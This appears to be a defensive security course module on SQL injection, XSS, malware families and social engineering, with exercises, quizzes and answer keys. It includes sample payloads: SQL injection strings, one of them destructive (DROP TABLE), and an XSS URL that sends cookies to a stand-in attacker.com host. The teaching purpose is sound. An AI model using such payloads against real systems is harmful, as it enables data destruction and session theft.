# Types of cyber attacks

> Objectives: recognize injections, XSS, the main types of malware and social engineering, and know the matching defenses.

Knowing attack techniques is essential to know how to defend. This module covers the most widespread and dangerous attacks.

## Injections: a classic OWASP Top 10 risk

Injection attacks happen when unvalidated data is sent to an interpreter (SQL, shell, LDAP). The best known is SQL injection.

### SQL injection

A vulnerable query builds SQL dynamically from unvalidated user data.

```sql
-- Vulnerable query (PHP)
SELECT * FROM users WHERE username = '$_GET[user]'

-- Malicious payload
username = ' OR '1'='1
-- Result: returns ALL users

-- Destructive payload
username = '; DROP TABLE users; --
```

The destructive payload only works if the database driver accepts several statements in one call. Many drivers refuse it (the Python SQLite driver does, for instance), but the first payload needs no such feature, so never rely on this.

### Defense: prepared statements

The reliable defense is to never concatenate user data into an SQL query.

```php
// PHP PDO — prepared statement
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = ?");
$stmt->execute([$username]);
// The parameter is treated as DATA, never as SQL
```

### Other types of injection

- **Command injection**: injecting shell commands through forms
- **LDAP injection**: manipulating directory queries
- **XPath injection**: targeting XML databases

---

## XSS: Cross-Site Scripting

XSS allows malicious JavaScript to be injected into a web page viewed by other users. It is a common vector for session theft and phishing.

### Reflected XSS

The malicious script is included in the URL and runs immediately.

```html
https://site.com/search?q=<script>document.location='http://attacker.com/steal?c='+document.cookie</script>
```

### Stored (persistent) XSS

The script is stored in the database and runs for every visitor. Often the most dangerous kind.

### XSS defenses

```javascript
// ✅ Safe — textContent encodes automatically
element.textContent = userInput;

// ❌ Dangerous — innerHTML parses markup (an <img onerror=...> runs code)
element.innerHTML = userInput;
```

Protective HTTP headers:

```
Content-Security-Policy: default-src 'self'; script-src 'self'
Set-Cookie: sessionid=abc123; HttpOnly; Secure; SameSite=Strict
```

---

## Malware: a complete taxonomy

### Ransomware

Encrypts the victim's files and demands a ransom for the decryption key. Examples: WannaCry (2017), LockBit, REvil. Main vectors: phishing, exposed RDP, unpatched vulnerabilities.

### RAT: Remote Access Trojan

Gives the attacker full remote control of the machine: keylogger, screenshots, webcam access. Examples: NjRAT, AsyncRAT, DarkComet.

### Worm

Spreads automatically across a network without human intervention, exploiting network vulnerabilities. Examples: Conficker; WannaCry spread through EternalBlue.

### Rootkit

Hides at the operating system or kernel level, making detection extremely difficult for ordinary antivirus software.

### Botnet

A network of infected machines controlled by a C2 (Command and Control) server. Used for distributed DDoS attacks, sending spam and mining cryptocurrency.

---

## Social engineering

Many successful attacks involve a social engineering component. Humans are still the weakest link.

### Phishing

A fraudulent email imitating a trusted organization to steal credentials or install malware. Sent in bulk.

### Spear phishing

A targeted, personalized version of phishing. The attacker researches the victim to make the email credible. Its success rate is much higher.

### Vishing and smishing

The same techniques by phone (vishing) or SMS (smishing). Increasingly used to bypass email filters.

### Pretexting

The attacker creates a believable fictional scenario to manipulate the victim. Example: pretending to be technical support.

### Protecting yourself from social engineering

Awareness and user training are the best defenses:

- Systematically verify the identity of whoever contacts you
- Never click links in urgent emails
- Call the organization directly to verify
- Enable MFA on all critical accounts

---

## Practice: recognising attacks

Work these out, type the answer and press **Check**.

```exercise
A login form builds its query by concatenating the typed user name into the SQL text. What is the name of the attack that this makes possible?
--- answer
sql injection
sqli
injection sql
--- explain
Unvalidated input reaches the SQL interpreter as code: SQL injection.
--- hint
The first attack of the chapter.
```

```exercise
Which defense keeps the SQL code and the user data apart, so that the data can never be run as code?
--- answer
prepared statements
prepared statement
parameterized queries
requêtes préparées
requêtes paramétrées
--- explain
Prepared statements (parameterized queries) send the query and the values separately.
--- hint
See the defense section right after SQL injection.
```

```exercise
A script is saved in the database and runs for every visitor who opens the page. Is this XSS reflected or stored? Answer with one word.
--- answer
stored
stored xss
persistent
persistent xss
stocké
xss stocké
persistant
--- explain
A script kept on the server and served to everyone is stored (persistent) XSS.
--- hint
Where does the script live?
```


## Key takeaways: attacks

- Keep data and code apart: prepared statements stop SQL injection.
- Treat user input as text, never as HTML; add a CSP and `HttpOnly` cookies against XSS.
- A worm spreads on its own and ransomware encrypts files: patches and offline backups limit both.
- Many attacks target people: verify identities and enable MFA.

## Quiz: attacks

```quiz
What is the most effective defense against SQL injection?
- [ ] Removing quotes from user input
- [x] Prepared statements with bound parameters
- [ ] Hiding error messages
> With prepared statements, user input is always treated as data and never as SQL.
```

```quiz
A comment containing a script is saved in the database and runs in every visitor's browser. What is this attack?
- [ ] Reflected XSS
- [x] Stored XSS
- [ ] CSRF
> The payload is stored on the server and served to everyone, which makes stored XSS the most dangerous variant.
```

```quiz
Which malware spreads automatically across a network without human action?
- [ ] A rootkit
- [ ] A RAT
- [x] A worm
> A worm exploits network vulnerabilities to copy itself from machine to machine, as WannaCry did.
```

```quiz
Which cookie attribute prevents JavaScript from reading a session cookie, limiting the damage of an XSS attack?
- [ ] `Secure`
- [ ] `SameSite=Strict`
- [x] `HttpOnly`
- [ ] `Path=/`
> `HttpOnly` hides the cookie from scripts, so an injected script cannot send it to an attacker. `Secure` only restricts it to HTTPS.
```

```flashcard
What is the most effective defense against SQL injection?
---
Prepared statements with bound parameters: they keep data and code apart.
```

```flashcard
Which measures protect against cross-site scripting (XSS)?
---
Treat user input as text, never as HTML; add a Content Security Policy; set cookies as `HttpOnly`.
```
